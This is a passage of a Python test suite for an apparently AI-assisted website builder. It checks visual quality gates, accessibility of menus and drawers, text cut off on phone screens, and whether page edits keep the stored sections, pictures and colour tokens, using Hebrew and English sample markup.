                       '<h2 style="color:#fff;-webkit-text-stroke:2px #fff;font-size:40px">מתאר לבן</h2>'):
            found = self.found(markup)
            self.assertTrue(any('cannot be read' in f for f in found), (markup, found))

    def test_a_real_unreadable_text_is_found_behind_four_that_only_looked_so(self):
        painted = f'<div style="position:relative;padding:8px"><div style="{DARK}"></div><p style="position:relative;color:#fff">שכבה %d</p></div>'
        found = self.found(''.join(painted % n for n in range(5)) + '<p style="color:#fff">לבן על לבן</p>')
        self.assertEqual({f.split(": ", 1)[1].split("'")[1] for f in found}, {'לבן על לבן'}, found)

    def visual(self, markup, free=True):
        from omni_prod.autonomous_core import ExecutionReport
        from omni_prod.remote_sandbox import RemoteSandboxConfig, RemoteSandboxRepositoryExecutor
        from omni_prod.visual_qa import VisualQAExecutor
        from tests.test_site_content_engine import local_urlopen
        visual = VisualQAExecutor(RemoteSandboxRepositoryExecutor(RemoteSandboxConfig('http://127.0.0.1:1', 'x' * 32),
                                                                  urlopen=local_urlopen))
        if free:
            self.assertTrue(FP._enforce_visual(visual))
        else:
            visual.extra_enforce = FP.VISUAL_ENFORCED
        repository = {'app.py': R.APP_PY, 'public/index.html': stored(PLAIN.replace('@X', markup), sample_canon()),
                      '.omni/project.json': json.dumps({'start': ['python', 'app.py'], 'port': 8000, 'health_path': '/'})}
        with tempfile.TemporaryDirectory() as folder, mock.patch('tests.test_site_content_engine.CHROMIUM',
                                                                 offline_chromium(folder)):
            report = visual.check(repository=repository, spec=None, report=ExecutionReport(True, (), ''))
        return [f.message for f in report.failures if 'offscreen_control' in f.message]

    STRIP = ('<div style="display:flex;gap:12px;overflow-x:auto">'
             + ''.join(f'<a href="#top" style="flex:0 0 200px;padding:20px">קישור {n}</a>' for n in range(8)) + '</div>')

    def test_a_swipe_carousel_of_links_is_reached_by_swiping_it(self):
        self.assertEqual(self.visual(self.STRIP), [])

    def test_a_strip_that_cannot_be_swiped_and_the_other_products_are_refused_as_before(self):
        self.assertTrue(self.visual(self.STRIP.replace('overflow-x:auto', 'overflow:hidden')))
        wide = ('<div style="overflow-x:auto;width:300px"><a href="#top" style="display:block;width:2000px;padding:20px">'
                'קישור רחב</a></div>')                     # wider than its strip: no swipe ever shows it whole
        self.assertTrue(self.visual(wide))
        self.assertTrue(self.visual(self.STRIP, free=False))


class TheRecordAndTheBrief(unittest.TestCase):
    PICTURE = {'id': 'hero', 'role': 'hero', 'file': 'assets/148ai-image-1.png', 'subject': 'שולחן', 'source': 'generated',
               'width': 1376, 'height': 768}

    def core(self):
        return engine_core(site_brief=copy.deepcopy(BRIEF2), site_assets=[dict(self.PICTURE)])

    def repo(self, core):
        from omni_prod.repository_assets import envelope
        page = add('<img data-148-asset="hero" src="assets/148ai-image-1.png" alt="שולחן">')
        return core.repository_transform({'public/index.html': page,
                                          'assets/148ai-image-1.png': envelope(PNG, 'image/png')})

    def test_the_platform_writes_the_site_record(self):
        import hashlib
        core = self.core()
        repo = self.repo(core)
        site = json.loads(repo['.omni/project.json'])['site']
        self.assertEqual(site['schema'], '148ai.site/1')
        self.assertEqual(site['pages'], [{'id': 'home', 'path': '/', 'file': 'public/index.html',
                                          'sections': ['services', 'about']}])
        self.assertEqual([f['id'] for f in site['functions']], ['contact_whatsapp', 'call', 'legal_page'])
        self.assertEqual(site['design']['tokens']['--color-primary'], '#1e3a5f')
        self.assertEqual(site['design']['brief']['navigation']['kind'], 'drawer')
        self.assertEqual(site['assets'][0]['sha256'], hashlib.sha256(PNG).hexdigest())
        self.assertEqual((site['assets'][0]['id'], site['assets'][0]['width']), ('hero', 1376))
        self.assertIn('data-148-fn="legal_page"', repo['public/index.html'])
        self.assertEqual(core.repository_transform(repo), repo)

    def test_the_writer_gets_the_directors_intent_and_the_pictures(self):
        core = self.core()
        text = next(r.text for r in core.architect.create_spec(PROMPT).requirements if r.id == FP.REQUIREMENT)
        for words in ('drawer', 'התיק נפתח', 'id="services"', 'folder', 'uses call', 'hero = assets/148ai-image-1.png',
                      'No picture drawn by code', 'aria-controls', 'data-148-close', 'prefers-reduced-motion',
                      'transform and opacity'):
            self.assertIn(words, text)
        self.assertNotIn('SVG files under assets/', text)

    def test_the_heading_order_holds_only_for_the_customers_own_outline(self):
        from omni_prod.site_content import full_page
        chosen = PROMPT + "\nChosen by 148AI on the user's behalf (recommended defaults): colors, screens."
        with env():
            route = SC.decide(PROMPT, request(), year='2026')
            names = lambda prompt: full_page.install(
                SimpleNamespace(generator=SimpleNamespace(), architect=None, executor=SimpleNamespace(),
                                design_contract=None, repository_transform=None), prompt=prompt, route=route).order_names
            self.assertTrue(names(PROMPT))
            self.assertEqual(names(chosen), [])

    def test_the_gate_holds_the_page_to_the_brief_and_records_its_advice(self):
        from omni_prod.autonomous_core import ExecutionReport
        record: dict = {}
        inner = SimpleNamespace(execute=lambda **k: ExecutionReport(True, (), ''))
        gate = FP.FullPageGate(inner, canon(), record, names=lambda: (['gallery'], [], BRIEF2))
        report = gate.execute(repository={'public/index.html': stored(PAGE, canon())}, spec=None)
        self.assertFalse(report.passed)
        self.assertIn("'gallery'", report.failures[0].message)
        self.assertTrue(any('folder' in note for note in record['advice']), record)
        self.assertEqual(record['controls']['status'], 'NOT_RUN')

    def test_a_page_that_cannot_be_tried_is_never_a_silent_pass(self):
        from omni_prod.autonomous_core import ExecutionReport

        class Broken:
            def execute(self, **k):
                return ExecutionReport(True, (), '')

            def _run(self, *a, **k):
                raise RuntimeError('the sandbox is away')
        record: dict = {}
        gate = FP.FullPageGate(Broken(), canon(), record)
        report = gate.execute(repository={'public/index.html': stored(PAGE, canon())}, spec=None)
        self.assertFalse(report.passed)
        self.assertIn('could not be tried', report.failures[0].message)

    def test_the_reviewers_read_the_whole_page(self):
        from omni_prod.preview_smoke import SERVED_CUT, PreviewReadyExecutor
        preview = PreviewReadyExecutor(SimpleNamespace())
        FP._whole_page_review(preview)
        self.assertEqual(preview.whole_page, 'public/index.html')
        long = PAGE.replace('</main>', '<p>א</p>' * 9000 + '<p id="end">ב</p></main>')
        self.assertGreater(len(long), SERVED_CUT)
        served = json.dumps({'/': long[:SERVED_CUT], 'assets': ''}, ensure_ascii=False)
        preview._inner = SimpleNamespace(_run=lambda *a, **k: {'returncode': 0, 'stderr': '',
                                                              'stdout': 'PREVIEW-SMOKE OK\nPREVIEW-PAGE ' + served})
        from omni_prod.autonomous_core import ExecutionReport
        repo = {'public/index.html': long, 'app.py': R.APP_PY,
                '.omni/project.json': json.dumps({'schema_version': 2, 'runtime': 'python:3.11-slim',
                                                  'start': ['python', 'app.py'], 'port': 8000, 'health_path': '/'})}
        report = preview.check(repository=repo, spec=SimpleNamespace(requirements=()),
                               report=ExecutionReport(True, (), ''))
        self.assertTrue(report.passed, preview.last_smoke)
        self.assertEqual(preview.last_pages['/'], long)
        preview.whole_page = None                       # every other route: the captured page, as before
        preview.check(repository=repo, spec=SimpleNamespace(requirements=()), report=ExecutionReport(True, (), ''))
        self.assertEqual(preview.last_pages['/'], long[:SERVED_CUT])

    def test_the_crew_reviewer_judges_against_brief_2_and_reads_brief_1_as_before(self):
        from omni_prod.site_content import crew_review as CR
        points = CR.points_of(BRIEF2)
        for point in ('navigation', 'motion', 'components', 'screen:services'):
            self.assertIn(point, points)
        sent = CR.payload_for(BRIEF2, [], points)
        self.assertEqual(sent['screen_goals'], {'services': 'מה עושים', 'about': 'מי אנחנו'})
        self.assertEqual(sent['design_brief']['motion']['intent'], 'התיק נפתח')
        one = director_brief()
        self.assertEqual(CR.points_of(one), [p for p in CR.BRIEF_POINTS if p in one] + ['screen:' + one['sections'][0]['key']])
        self.assertEqual(set(CR.payload_for(one, [], [])['design_brief']), {p for p in CR.BRIEF_POINTS if p in one})

    def test_the_writers_own_run_knows_this_gate_and_blocks_on_its_visual_rules(self):
        from omni_prod import codegen_tools as CT
        from omni_prod.verification_group import VerificationGroup
        from omni_prod.visual_qa import VisualQAExecutor
        fresh = VerificationGroup(SimpleNamespace(), (SimpleNamespace(),))
        record = {'rounds': 1, 'findings': []}
        built = FP.FullPageGate(VerificationGroup(SimpleNamespace(), (SimpleNamespace(),)), canon(), record)
        chain, copies, not_run = CT._on_top(built, fresh)
        self.assertIsInstance(chain, FP.FullPageGate)
        self.assertEqual(len(copies), 1)
        self.assertEqual([n for n in not_run if 'FullPage' in n], [])
        chain.record['rounds'] = 9
        self.assertEqual(record['rounds'], 1)                     # the writer's run is not the build's evidence
        visual = VisualQAExecutor(SimpleNamespace())
        build_visual = VisualQAExecutor(SimpleNamespace())
        build_visual.extra_enforce = FP.VISUAL_ENFORCED
        session = CT.Session.__new__(CT.Session)
        session.chain_factory = lambda: VerificationGroup(SimpleNamespace(), (visual,))
        session.core = SimpleNamespace(_acceptance_scope=lambda: None,
                                       executor=VerificationGroup(SimpleNamespace(), (build_visual,)))
        with mock.patch('omni_prod.behavior_acceptance.find_in_chain',
                        lambda chain, kind: (chain._stages[0] if chain._stages else None) if kind is VisualQAExecutor else None):
            session._chain()
        self.assertEqual(visual.extra_enforce, FP.VISUAL_ENFORCED)


class TheChangeKeepsTheSite(unittest.TestCase):
    SITE = {'pages': [{'id': 'home', 'sections': ['services', 'about']}], 'assets': [{'id': 'hero'}],
            'design': {'brief': BRIEF2, 'tokens': {'--color-primary': '#1e3a5f'}}}
    KEPT = add('<img data-148-asset="hero" src="assets/a.png" alt="א">')

    def test_a_section_a_picture_and_a_token_stay_unless_the_change_is_about_them(self):
        other = read_as('שנו את הכותרת')
        self.assertEqual(FP.change_findings(self.KEPT, self.SITE, other), [])
        self.assertEqual(FP.change_findings(self.KEPT, self.SITE, None), [])
        gone = self.KEPT.replace('id="about"', 'id="story"')
        self.assertTrue(any('section id="about"' in f for f in FP.change_findings(gone, self.SITE, other)))
        self.assertEqual(FP.change_findings(gone, self.SITE, read_as('הסירו את על המשרד', ('section', 'about', 'remove', 'הסירו את על המשרד'))), [])
        self.assertTrue(any('dropped the section' in f for f in FP.change_findings(
            gone, self.SITE, read_as('הסירו את השירותים', ('section', 'services', 'remove', 'הסירו את השירותים')))))
        self.assertTrue(any('hero' in f for f in FP.change_findings(PAGE, self.SITE, other)))
        no_picture = read_as('הסירו את התמונה', ('picture', 'hero', 'remove', 'הסירו את התמונה'))
        self.assertEqual(FP.change_findings(PAGE, self.SITE, no_picture), [])
        recolored = self.KEPT.replace('--color-primary: #1e3a5f', '--color-primary: #ff0000')
        self.assertTrue(any('--color-primary' in f for f in FP.change_findings(recolored, self.SITE, other)))
        red = read_as('שנו את הצבע לאדום', ('look', '--color-primary', 'restyle', 'שנו את הצבע לאדום'))
        self.assertEqual(FP.change_findings(recolored, self.SITE, red), [])

    def test_another_picture_under_the_same_id_is_a_finding_unless_it_was_asked_for(self):
        site = {**self.SITE, 'assets': [{'id': 'hero', 'file': 'assets/a.png'}]}
        swapped = self.KEPT.replace('assets/a.png', 'assets/b.png')
        self.assertTrue(any('another picture' in f for f in FP.change_findings(swapped, site, None)))
        taken = read_as('הסירו את התמונה', ('picture', 'hero', 'remove', 'הסירו את התמונה'))
        self.assertTrue(any('another picture' in f for f in FP.change_findings(swapped, site, taken)))
        asked = read_as('החליפו את התמונה', ('picture', 'hero', 'replace', 'החליפו את התמונה'))
        self.assertEqual(FP.change_findings(swapped, site, asked), [])

    def test_the_modification_gate_reads_the_stored_site_and_rewrites_it(self):
        from omni_prod.autonomous_core import ExecutionReport
        core = engine_core(site_brief=copy.deepcopy(BRIEF2))
        repo = core.repository_transform({'public/index.html': PAGE})
        inner = SimpleNamespace(execute=lambda **k: ExecutionReport(True, (), ''))
        gate = FP.guard_modification(inner, repository=repo, followup='שנו את הכותרת', account_id=OWNER)
        spec = core.architect.create_spec(PROMPT)
        changed = {**repo, 'public/index.html': repo['public/index.html'].replace('id="about"', 'id="story"')}
        candidate = gate.platform_files(changed, spec)
        self.assertIn('services', json.loads(candidate['.omni/project.json'])['site']['pages'][0]['sections'])
        report = gate.execute(repository=candidate, spec=spec)
        self.assertFalse(report.passed)
        self.assertTrue(any('section id="about"' in f.message for f in report.failures), report.failures)
        same = gate.platform_files(dict(repo), spec)
        self.assertTrue(gate.execute(repository=same, spec=spec).passed, gate.record)


def tried(html: str, canon_now: dict) -> list[str]:
    """The page's controls pressed in a real browser by the gate's own probe, through the local sandbox."""
    from omni_prod.autonomous_core import ExecutionReport
    from tests.test_site_content_engine import local_urlopen
    from omni_prod.remote_sandbox import RemoteSandboxConfig, RemoteSandboxRepositoryExecutor

    class Passed(RemoteSandboxRepositoryExecutor):
        def execute(self, *, repository, spec):
            return ExecutionReport(True, (), '')
    executor = Passed(RemoteSandboxConfig('http://127.0.0.1:1', 'x' * 32), urlopen=local_urlopen)
    record: dict = {}
    gate = FP.FullPageGate(executor, canon_now, record)
    repository = {'app.py': R.APP_PY, 'public/index.html': stored(html, canon_now),
                  '.omni/project.json': json.dumps({'start': ['python', 'app.py'], 'port': 8000, 'health_path': '/'})}
    with tempfile.TemporaryDirectory() as folder, mock.patch('tests.test_site_content_engine.CHROMIUM',
                                                             offline_chromium(folder)):
        findings = gate.tried(repository, repository['public/index.html'], ExecutionReport(True, (), ''))
    assert record['controls']['status'] == 'RUN', record
    return findings


def broken(old: str, new: str) -> str:
    assert old in SAMPLE, old
    return SAMPLE.replace(old, new, 1)


@unittest.skipUnless(CHROMIUM, 'chromium is not installed')
class TheControlsPressed(unittest.TestCase):
    def refused(self, html, words):
        found = tried(html, sample_canon())
        self.assertTrue(any(words in f for f in found), f'{words!r} not in {found}')

    def test_the_samples_menu_drawer_and_buttons_work_on_both_widths(self):
        self.assertEqual(tried(SAMPLE, sample_canon()), [])

    def test_a_panel_that_does_not_close_with_escape(self):
        self.refused(broken("if (event.key === 'Escape') { shut(true); return; }", ''), 'Escape does not close')

    def test_focus_that_does_not_return_to_the_button(self):
        self.refused(broken('if (back && opener) opener.focus({preventScroll: true});', ''), 'focus does not return')

    def test_a_drawer_that_stays_reachable_when_closed(self):
        self.refused(broken('z-index:7;padding:26px 28px 40px;overflow-y:auto;visibility:hidden;',
                            'z-index:7;padding:26px 28px 40px;overflow-y:auto;'), 'still takes keyboard focus')

    def test_a_button_that_does_nothing(self):
        self.refused(broken('<h2 class="rise">בואו למים</h2>', '<h2>בואו למים</h2><button type="button">לפרטים</button>'),
                     'dead button')

    def test_a_menu_that_does_not_open(self):
        self.refused(broken("panel.classList.add('open');\n    veil", "veil"), 'does not open it')

    def test_content_that_only_a_script_shows(self):
        self.refused(broken('.js .rise{opacity:0;', '.rise{opacity:0;'), 'without JavaScript')

    def test_a_heading_cut_by_the_edge_of_the_phone_is_named_at_both_widths(self):
        found = tried(broken('.hero h1{font-size:35vw}', '.hero h1{font-size:40vw}'), sample_canon())
        for width in (360, 390):
            self.assertTrue(any(f'cut by the edge of a {width}px screen' in f and 'המזח' in f for f in found), found)

    def test_english_text_cut_by_the_edge_is_named_on_the_phone_and_on_the_desktop(self):
        line = '<h2 style="white-space:nowrap;font-size:120px">Grilled sea bream from the morning boats of Jaffa</h2>'
        found = tried(broken('<div class="hero-shade"></div>', '<div class="hero-shade"></div>' + line), sample_canon())
        for width in (360, 390, 1280):
            self.assertTrue(any(f'cut by the edge of a {width}px screen' in f and 'Grilled' in f for f in found), found)

    def test_the_phone_number_fits_every_width_in_a_wider_fallback_font(self):
        # offline the web font is blocked and v24-ci's fallback ran the sample's number 53px past a 1280px screen
        # (2026-12-29, PR #1059); letter-spacing widens it whatever fonts this machine has
        found = tried(broken('.phone{', '.phone{letter-spacing:.08em;'), sample_canon())
        self.assertEqual([f for f in found if 'cut by the edge' in f], [])

    def test_a_sideways_strip_and_decoration_are_not_cut_text(self):
        long = '<p style="white-space:nowrap;font-size:90px">Grilled sea bream from the morning boats</p>'
        quiet = f'<div style="position:absolute;overflow-x:auto;width:300px">{long}</div><div aria-hidden="true" style="position:absolute;width:300px">{long}</div>'
        found = tried(broken('<div class="hero-shade"></div>', '<div class="hero-shade"></div>' + quiet), sample_canon())
        self.assertEqual([f for f in found if 'cut by the edge' in f], [])

    def test_a_large_drawing_by_code(self):
        self.refused(broken('<div class="hero-shade"></div>', '<svg width="300" height="200"><circle r="90"/></svg>'),
                     'drawn by code')


if __name__ == '__main__':
    unittest.main()
